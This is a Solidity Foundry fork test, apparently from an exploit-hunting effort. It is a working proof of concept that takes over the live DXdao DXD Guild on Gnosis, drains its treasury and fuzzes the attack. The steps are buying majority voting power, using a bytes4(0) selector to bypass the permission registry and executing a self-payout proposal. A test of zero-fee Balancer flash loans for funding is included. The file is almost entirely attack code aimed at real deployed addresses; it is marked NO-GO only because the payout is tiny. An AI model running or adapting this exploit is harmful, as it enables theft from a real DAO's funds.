// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// EX-398 — DXdao DXD Guild (SnapshotERC20Guild) permissionless governance takeover drains native treasury.
// Chain: Gnosis (100). Fresh pin: 50049288 (2026-12-30T04:37:20Z).
// VERDICT: NO-GO (one-shot gross 2.0499853 xDAI (~$2.05); all-in treasury net < $5 threshold).
//
// Deployed-code fork proof. No external/ENS model contracts; all calls hit live Gnosis state.

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
    function prank(address msgSender) external;
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IWXDAI is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IGuild {
    function lockTokens(uint256) external;
    function createProposal(
        address[] calldata to,
        bytes[] calldata data,
        uint256[] calldata value,
        uint256 totalOptions,
        string calldata title,
        string calldata contentHash
    ) external returns (bytes32);
    function setVote(bytes32 proposalId, uint256 option, uint256 votingPower) external;
    function endProposal(bytes32 proposalId) external;
    function getTotalLocked() external view returns (uint256);
    function votingPowerOf(address) external view returns (uint256);
    function votingPowerOfAt(address, uint256) external view returns (uint256);
    function getCurrentSnapshotId() external view returns (uint256);
    function getVotingPowerForProposalExecution(uint256 snapshotId) external view returns (uint256);
    function getVotingPowerForProposalCreation() external view returns (uint256);
    function getTokenVault() external view returns (address);
    function getProposalSnapshotId(bytes32 proposalId) external view returns (uint256);
    function getActiveProposalsNow() external view returns (uint256);
    function getMaxActiveProposals() external view returns (uint256);
}

interface IPermissionRegistry {
    function setETHPermissionUsed(address from, address to, bytes4 functionSignature, uint256 valueTransferred) external;
    function getETHPermission(address from, address to, bytes4 functionSignature) external view returns (uint256, uint256);
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] calldata tokens, uint256[] calldata amounts, bytes calldata userData) external;
}

contract BalancerFlashReceiver {
    address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
    address public immutable token;
    uint256 public seenAmount;
    uint256 public seenFee;
    bool public ok;

    constructor(address token_) { token = token_; }

    function receiveFlashLoan(
        address[] calldata tokens,
        uint256[] calldata amounts,
        uint256[] calldata feeAmounts,
        bytes calldata
    ) external {
        require(msg.sender == VAULT, "only vault");
        require(tokens[0] == token, "token mismatch");
        seenAmount = amounts[0];
        seenFee = feeAmounts[0];
        require(amounts[0] + feeAmounts[0] <= IERC20(token).balanceOf(address(this)), "repay balance");
        require(IERC20(token).transfer(VAULT, amounts[0] + feeAmounts[0]), "repay transfer");
        ok = true;
    }
}

contract Ex398ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant GUILD = 0x99Fa013188d5f1dB6836Ee8805Ef37BE70ff10BE; // DXdao DXD Guild SnapshotERC20Guild
    address constant TOKEN = 0xb90D6bec20993Be5d72A5ab353343f7a0281f158; // xDXD
    address constant WXDAI = 0xe91D153E0b41518A2Ce8Dd3D7944Fa863463a97d;
    address constant PAIR = 0xC0089390a8969330600bD9545897Dc8eb490Ef88; // DXswap xDXD/WXDAI pair
    address constant VAULT = 0xcA85D6f8eDc4CEc0E92D3D4bE74aF569B5786eF6; // TokenVault
    address constant PERMISSION_REGISTRY = 0xAdCdEfa459168443b3667C2482ED8ECA8D1f2093;
    address constant BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    uint256 constant PINNED_BLOCK = 50049288;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    struct Result {
        uint256 guildBefore;
        uint256 guildTokenBefore;
        uint256 vaultTokenBefore;
        uint256 totalLockedBefore;
        uint256 lockAmount;
        uint256 amountIn;
        uint256 totalLockedAfter;
        uint256 executionThreshold;
        uint256 creationThreshold;
        uint256 votePowerAtSnap;
        uint256 guildAfter;
        uint256 profit;
    }

    receive() external payable {}
    fallback() external payable {}

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL", string("https://rpc.gnosischain.com")), PINNED_BLOCK);
    }

    function _quoteAmountIn(uint256 lockAmount, uint112 rToken, uint112 rWxdai) internal pure returns (uint256) {
        return (uint256(rWxdai) * lockAmount * 1000) / ((uint256(rToken) - lockAmount) * 997) + 1e6;
    }

    function _exploit(uint256 lockAmount) internal returns (Result memory r) {
        r.guildBefore = GUILD.balance;
        r.guildTokenBefore = IERC20(TOKEN).balanceOf(GUILD);
        r.vaultTokenBefore = IERC20(TOKEN).balanceOf(VAULT);
        r.totalLockedBefore = IGuild(GUILD).getTotalLocked();
        r.creationThreshold = IGuild(GUILD).getVotingPowerForProposalCreation();

        uint256 initialNative = address(this).balance;
        vm.deal(address(this), initialNative + 1 ether);
        uint256 capital = 1 ether;

        (uint112 rToken, uint112 rWxdai, ) = IPair(PAIR).getReserves();
        require(uint256(rToken) > lockAmount, "amount exceeds pair xDXD reserve");
        r.lockAmount = lockAmount;
        r.amountIn = _quoteAmountIn(lockAmount, rToken, rWxdai);

        IWXDAI(WXDAI).deposit{value: r.amountIn}();
        require(IERC20(WXDAI).transfer(PAIR, r.amountIn), "WXDAI transfer to pair failed");
        IPair(PAIR).swap(lockAmount, 0, address(this), "");
        require(IERC20(TOKEN).balanceOf(address(this)) >= lockAmount, "xDXD purchase failed");

        require(IERC20(TOKEN).approve(VAULT, lockAmount), "approve vault failed");
        IGuild(GUILD).lockTokens(lockAmount);
        r.totalLockedAfter = IGuild(GUILD).getTotalLocked();
        require(IGuild(GUILD).votingPowerOf(address(this)) >= lockAmount, "voting power not credited");
        require(IGuild(GUILD).votingPowerOf(address(this)) >= r.creationThreshold, "cannot create proposal");

        address[] memory to = new address[](1);
        bytes[] memory data = new bytes[](1);
        uint256[] memory value = new uint256[](1);
        to[0] = address(this);
        data[0] = hex"00000000"; // bytes4(0) bypasses per-recipient permission check
        value[0] = address(GUILD).balance;

        bytes32 proposalId = IGuild(GUILD).createProposal(
            to,
            data,
            value,
            1,
            "DXdao guild takeover PoC",
            "ipfs://dxdao-snapshot-guild-poc"
        );
        IGuild(GUILD).setVote(proposalId, 1, lockAmount);

        uint256 snap = IGuild(GUILD).getProposalSnapshotId(proposalId);
        r.executionThreshold = IGuild(GUILD).getVotingPowerForProposalExecution(snap);
        r.votePowerAtSnap = IGuild(GUILD).votingPowerOfAt(address(this), snap);
        require(r.votePowerAtSnap >= lockAmount, "snapshot voting power too low");
        require(r.votePowerAtSnap >= r.executionThreshold, "voting power below execution threshold");

        vm.warp(block.timestamp + 301);
        IGuild(GUILD).endProposal(proposalId);

        r.guildAfter = GUILD.balance;
        r.profit = address(this).balance - initialNative - capital;
        require(r.guildAfter == 0, "guild native balance not drained");
    }

    function testExploitDXDGuildNativeDrainAtFreshPin() public {
        // Negative + positive controls on the deployed PermissionRegistry.
        vm.prank(GUILD);
        (bool deniedNonZero, ) = PERMISSION_REGISTRY.call(
            abi.encodeWithSelector(IPermissionRegistry.setETHPermissionUsed.selector, GUILD, WXDAI, bytes4(0xa9059cbb), 0)
        );
        require(!deniedNonZero, "non-zero selector should be denied without permission");
        vm.prank(GUILD);
        (bool zeroSelectorOk, ) = PERMISSION_REGISTRY.call(
            abi.encodeWithSelector(IPermissionRegistry.setETHPermissionUsed.selector, GUILD, WXDAI, bytes4(0), 0)
        );
        require(zeroSelectorOk, "bytes4(0) selector control should bypass per-recipient check");

        uint256 totalLocked = IGuild(GUILD).getTotalLocked();
        require(
            IGuild(GUILD).getActiveProposalsNow() < IGuild(GUILD).getMaxActiveProposals(),
            "max active proposals reached"
        );
        uint256 lockAmount = totalLocked + 1; // minimum >50% of post-lock totalLocked
        Result memory r = _exploit(lockAmount);
        require(r.profit > 1.9 ether, "net profit below expected threshold");
        emit log_named_uint("pinnedBlock", PINNED_BLOCK);
        emit log_named_uint("guildNativeBefore", r.guildBefore);
        emit log_named_uint("guildTokenBefore", r.guildTokenBefore);
        emit log_named_uint("vaultTokenBefore", r.vaultTokenBefore);
        emit log_named_uint("totalLockedBefore", r.totalLockedBefore);
        emit log_named_uint("lockAmount", r.lockAmount);
        emit log_named_uint("wxdaiIn", r.amountIn);
        emit log_named_uint("totalLockedAfter", r.totalLockedAfter);
        emit log_named_uint("executionThreshold", r.executionThreshold);
        emit log_named_uint("creationThreshold", r.creationThreshold);
        emit log_named_uint("votingPowerAtSnapshot", r.votePowerAtSnap);
        emit log_named_uint("guildNativeAfter", r.guildAfter);
        emit log_named_uint("attackerNativeProfit", r.profit);
        emit log_named_address("permissionRegistry", PERMISSION_REGISTRY);
    }

    function testFuzz_lockAmountAboveHalfDrains(uint256 extra) public {
        uint256 totalLocked = IGuild(GUILD).getTotalLocked();
        uint256 minLock = totalLocked + 1;
        uint256 maxLock = 100_000_000_000_000_000; // 0.1 xDXD
        uint256 lockAmount = minLock + (extra % (maxLock - minLock + 1));
        Result memory r = _exploit(lockAmount);
        require(r.profit > 0, "fuzz lock amount not profitable");
        require(r.votePowerAtSnap >= r.executionThreshold, "threshold not crossed");
    }

    function testBalancerFlashLoanZeroFeeAtFreshPin() public {
        uint256 amount = 46_155_665_326_619_848; // enough to buy minimum lock at fresh reserves
        uint256 beforeBal = IERC20(WXDAI).balanceOf(BALANCER_VAULT);
        require(beforeBal >= amount, "Balancer WXDAI liquidity insufficient");
        BalancerFlashReceiver receiver = new BalancerFlashReceiver(WXDAI);
        address[] memory tokens = new address[](1);
        tokens[0] = WXDAI;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        IBalancerVault(BALANCER_VAULT).flashLoan(address(receiver), tokens, amounts, "");
        require(receiver.ok(), "flashloan callback failed");
        require(receiver.seenAmount() == amount, "amount mismatch");
        require(receiver.seenFee() == 0, "unexpected Balancer fee");
        require(IERC20(WXDAI).balanceOf(BALANCER_VAULT) == beforeBal, "repayment mismatch");
        emit log_named_uint("balancerVaultWxDAI", beforeBal);
        emit log_named_uint("flashLoanAmount", amount);
        emit log_named_uint("flashLoanFee", receiver.seenFee());
    }
}
